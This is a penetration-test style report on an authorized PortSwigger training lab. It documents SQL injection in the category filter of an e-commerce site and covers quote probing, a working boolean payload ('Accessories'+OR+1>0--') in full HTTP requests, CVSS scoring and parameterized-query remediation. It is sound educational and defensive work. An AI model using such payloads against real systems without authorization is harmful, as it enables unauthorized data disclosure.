# Vulnerability Assessment Report 01: SQL Injection in Product Category Filter (`WHERE` Clause)

## 1. Executive Summary

During a manual web application security assessment of an authorized PortSwigger Web Security Academy e-commerce lab, a **High-severity SQL Injection** vulnerability (`CWE-89`) was identified in the product category filtering endpoint (`GET /filter?category=<value>`).

The application concatenates the user-supplied `category` query parameter directly into a backend SQL `SELECT` statement without parameterization or strict input validation. By supplying crafted SQL boolean logic and comment syntax, an unauthenticated user can bypass the application's `released = 1` visibility filter and retrieve hidden, unreleased product records from the database.

Remediation requires replacing dynamic SQL string concatenation with **parameterized queries (prepared statements)** and enforcing strict allowlist validation on accepted category values.

---

## 2. Assessment Details

| Field | Details |
|---|---|
| **Assessment ID** | WEB-01 |
| **Vulnerability Title** | Unauthenticated SQL Injection in `category` Filter (`WHERE` Clause) |
| **Target Environment** | PortSwigger Web Security Academy (Authorized Training Lab) |
| **Lab Name** | *SQL injection vulnerability in WHERE clause allowing retrieval of hidden data* |
| **Target Host** | `https://<LAB-ID>.web-security-academy.net` *(sanitized)* |
| **Affected Endpoint** | `GET /filter` |
| **Affected Parameter** | `category` (URL query parameter) |
| **Authentication Required** | None (Unauthenticated) |
| **Assessment Date** | 2026-12-22 |
| **Tools Used** | Burp Suite Community Edition `v2026.12.4` (Proxy, HTTP History, Repeater), Burp Built-in Chromium |

---

## 3. Vulnerability Description

When a user selects a product category on the storefront (for example, **Accessories**), the browser sends a `GET` request to `/filter?category=Accessories`. On the backend, the web application constructs a SQL query similar to the following to return only released products in the chosen category:

```sql
SELECT * FROM products WHERE category = 'Accessories' AND released = 1
```

Because the `category` query parameter is concatenated directly into the SQL string rather than bound as a typed query parameter, SQL metacharacters supplied by the client—such as a single quote (`'`), boolean operators (`OR`), and SQL comment markers (`--`)—break out of the string literal and alter the structure of the `WHERE` clause.

Specifically, injecting a closing quote, an always-true boolean condition, and a trailing SQL comment causes the database to evaluate the `WHERE` clause as `TRUE` for all rows in the `products` table while ignoring the `AND released = 1` business-logic filter.

---

## 4. Severity Assessment

| Attribute | Value |
|---|---|
| **Severity Rating** | **High** |
| **CVSS v3.1 Base Score** | **7.5** |
| **CVSS v3.1 Vector** | `CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N` |
| **CWE Classification** | `CWE-89` – Improper Neutralization of Special Elements used in an SQL Command ('SQL Injection') |
| **OWASP Top 10 (2021)** | `A03:2021` – Injection |

### Metric Justification
- **Attack Vector (`AV:N`):** Exploitable remotely over HTTPS with any standard HTTP client or browser.
- **Attack Complexity (`AC:L`):** Requires no special conditions, timing, or environment-specific tuning; reliably reproducible on every request.
- **Privileges Required (`PR:N`):** The `/filter` endpoint is publicly accessible without authentication.
- **User Interaction (`UI:N`):** No action from a victim user is required.
- **Scope (`S:U`):** Impact is confined to the application's database data served via the web application.
- **Confidentiality (`C:H`):** Unauthenticated SQL injection in a `SELECT` query represents a high confidentiality risk across database queries if left unpatched. *(Scope note: during this non-destructive assessment, testing was intentionally limited to validating unauthorized read-only retrieval of unreleased product records.)*
- **Integrity (`I:N`) & Availability (`A:N`):** Scored as `None` because only read-only data disclosure was tested and validated; no data modification or service disruption was attempted.

---

## 5. Testing Methodology

Testing followed a structured, manual verification workflow inside Burp Suite:

1. **Scope & Environment Verification:** Configured Burp Target Scope to `^.*\.web-security-academy\.net$` and enabled in-scope filtering in **Proxy → HTTP history** to isolate authorized lab traffic.
2. **Reconnaissance:** Browsed the storefront normally (`All`, category filters, and product detail views) to map parameterized endpoints (`/filter?category=...` and `/product?productId=...`) and establish baseline behavior.
3. **Baseline Capture:** Sent `GET /filter?category=Accessories` from **Proxy → HTTP history** to **Burp Repeater** and recorded the unmodified `200 OK` response (`5025` bytes, 3 released Accessories products).
4. **Diagnostic SQL Syntax Probing:** Tested balanced vs. unbalanced single quotes (`Accessories'` vs. `Accessories''`) to distinguish genuine SQL parsing from generic input rejection.
5. **Controlled Validation:** Constructed a read-only boolean condition with a trailing SQL comment in Repeater, verified the response size jump, and confirmed the exposure of hidden products visually in Burp's Chromium browser.

---

## 6. Proof of Concept

### Step-by-Step Comparison in Burp Repeater

| Test Case | `category` Value Sent | HTTP Status | Response Size | Interpretation |
|---|---|---:|---:|---|
| 1. Baseline | `Accessories` | `200 OK` | `5025` bytes | Normal response returning 3 released Accessories products. |
| 2. Single-quote probe | `Accessories'` | `500 Internal Server Error` | `2619` bytes | Unbalanced single quote broke backend SQL syntax. |
| 3. Balanced-quote probe | `Accessories''` | `200 OK` | `3840` bytes | Escaped quote restored valid SQL syntax; 0 matching categories returned (empty template). |
| 4. Boolean validation | `Accessories'+OR+1>0--` | `200 OK` | `14735` bytes | Bypassed `AND released = 1` and returned all products (released + unreleased). |

### Baseline Request (Sanitized)

```http
GET /filter?category=Accessories HTTP/2
Host: <LAB-ID>.web-security-academy.net
Cookie: session=<REDACTED>
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/159.0.0.0 Safari/537.36
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8
```

**Baseline Response Summary:** `HTTP/2 200 OK` (`5025` bytes total response).

### Validation Request (Sanitized)

```http
GET /filter?category=Accessories'+OR+1>0-- HTTP/2
Host: <LAB-ID>.web-security-academy.net
Cookie: session=<REDACTED>
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/159.0.0.0 Safari/537.36
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8
```

**Resulting Backend SQL Logic:**

```sql
SELECT * FROM products WHERE category = 'Accessories' OR 1>0--' AND released = 1
```

**Validation Response Summary:** `HTTP/2 200 OK` (`14735` bytes total response—nearly 3× the baseline size, returning all released and unreleased products in the catalog).

---

## 7. Evidence and Screenshots

All screenshots were captured directly from Burp Suite Repeater and Burp's built-in Chromium browser and sanitized to remove session cookies.

### 7.1 Baseline Request (`200 OK`, `5025` bytes)
![Baseline category filter request in Burp Repeater](./evidence/01-baseline-category-request.png)

### 7.2 SQL Syntax Error Triggered by Single Quote (`500 Internal Server Error`, `2619` bytes)
![Single-quote syntax probe returning HTTP 500 in Burp Repeater](./evidence/02-sqli-syntax-error-500.png)

### 7.3 Validated Boolean SQL Injection in Repeater (`200 OK`, `14735` bytes)
![Validated SQL injection returning all products in Burp Repeater](./evidence/03-sqli-repeater-validation-200.png)

### 7.4 Browser Verification Showing Hidden Products Retrieved & Lab Solved
![Burp Chromium showing hidden products and lab solved banner](./evidence/04-browser-hidden-products-solved.png)

---

## 8. Business Impact

In a production e-commerce or enterprise web application, this vulnerability creates significant risk:

- **Disclosure of Confidential / Unreleased Business Data:** Attackers or competitors can view embargoed product launches, internal draft listings, pre-release pricing, or restricted catalog entries before authorization.
- **Escalation to Broader Database Exposure:** Because the flaw stems from unparameterized SQL construction, an attacker could potentially leverage the same injection point (e.g., via `UNION`-based queries) to read other tables accessible to the database account, such as customer PII or account credentials.
- **Reputational & Compliance Risk:** Unauthorized disclosure of internal or customer data can erode customer trust and trigger contractual or regulatory disclosure requirements.

---

## 9. Remediation Recommendations

### 1. Use Parameterized Queries / Prepared Statements (Primary Fix)
Never concatenate user input directly into SQL strings. Bind every user-supplied value as a query parameter so the database engine strictly separates SQL instructions from data.

**Example (Python — DB-API / `psycopg`):**
```python
# Secure: parameterized query
cursor.execute(
    "SELECT * FROM products WHERE category = %s AND released = 1",
    (category,)
)
```

**Example (Node.js — `pg`):**
```javascript
// Secure: parameterized query
const result = await pool.query(
  "SELECT * FROM products WHERE category = $1 AND released = 1",
  [category]
);
```

### 2. Enforce Strict Server-Side Allowlisting (Defense in Depth)
Because product categories come from a known, finite set of values, validate the `category` parameter against a server-side allowlist (or map category IDs to integer keys) and reject unexpected input with `400 Bad Request`.

### 3. Apply Principle of Least Privilege to Database Accounts
Ensure the web application's database user only has `SELECT` permissions on the specific tables/views required for storefront browsing, limiting blast radius if any query flaw occurs.

### 4. Return Generic Error Responses
Avoid exposing raw database exceptions or stack traces to end users; log errors internally while returning a generic error response to clients.

---

## 10. References

- PortSwigger Web Security Academy – [SQL Injection](https://portswigger.net/web-security/sql-injection)
- OWASP Top 10 (2021) – [A03:2021 – Injection](https://owasp.org/Top10/A03_2021-Injection/)
- OWASP Cheat Sheet Series – [SQL Injection Prevention Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/SQL_Injection_Prevention_Cheat_Sheet.html)
- MITRE CWE – [CWE-89: SQL Injection](https://cwe.mitre.org/data/definitions/89.html)
- FIRST – [CVSS v3.1 Specification](https://www.first.org/cvss/v3.1/specification-document)

---

## 11. Conclusion

Manual testing with Burp Suite Proxy and Repeater confirmed an unauthenticated **High-severity SQL Injection** vulnerability (`CVSS 7.5`) in the `/filter` endpoint's `category` parameter. Diagnostic quote probing (`500` vs. `200`) followed by a read-only boolean validation (`Accessories'+OR+1>0--`) demonstrated complete bypass of the `released = 1` filter, increasing the response from `5025` bytes to `14735` bytes and exposing unreleased catalog items. Implementing parameterized queries alongside strict allowlist validation fully remediates this vulnerability.
